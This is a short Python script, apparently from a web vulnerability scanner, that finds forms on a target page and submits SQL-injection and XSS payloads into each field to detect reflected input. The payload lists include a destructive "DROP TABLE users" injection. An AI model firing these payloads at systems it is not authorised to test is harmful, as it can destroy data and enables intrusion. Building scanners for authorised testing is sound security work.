import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin

SQL_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "'; DROP TABLE users; --"
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>"
]

HEADERS = {
    "User-Agent": "WAVS-Scanner/1.0"
}

def test_input_fields(target_url):
    results = []

    try:
        response = requests.get(target_url, headers=HEADERS, timeout=10)
        soup = BeautifulSoup(response.text, "html.parser")

        forms = soup.find_all("form")

        if not forms:
            results.append("ℹ No forms found on target.")
            return results

        for form in forms:
            action = form.get("action", "")
            method = form.get("method", "get").lower()
            inputs = form.find_all("input")

            form_url = urljoin(target_url, action)

            for payload in SQL_PAYLOADS + XSS_PAYLOADS:
                data = {}

                for input_tag in inputs:
                    name = input_tag.get("name")
                    if name:
                        data[name] = payload

                try:
                    if method == "post":
                        res = requests.post(form_url, data=data, headers=HEADERS, timeout=10)
                    else:
                        res = requests.get(form_url, params=data, headers=HEADERS, timeout=10)

                    if payload in res.text:
                        results.append(
                            f"⚠ Reflected input detected\n"
                            f"Payload: {payload}\n"
                            f"URL: {form_url}\n"
                        )

                except requests.RequestException as e:
                    results.append(f"❌ Request failed: {str(e)}")

    except Exception as e:
        results.append(f"❌ Error during input testing: {str(e)}")

    return results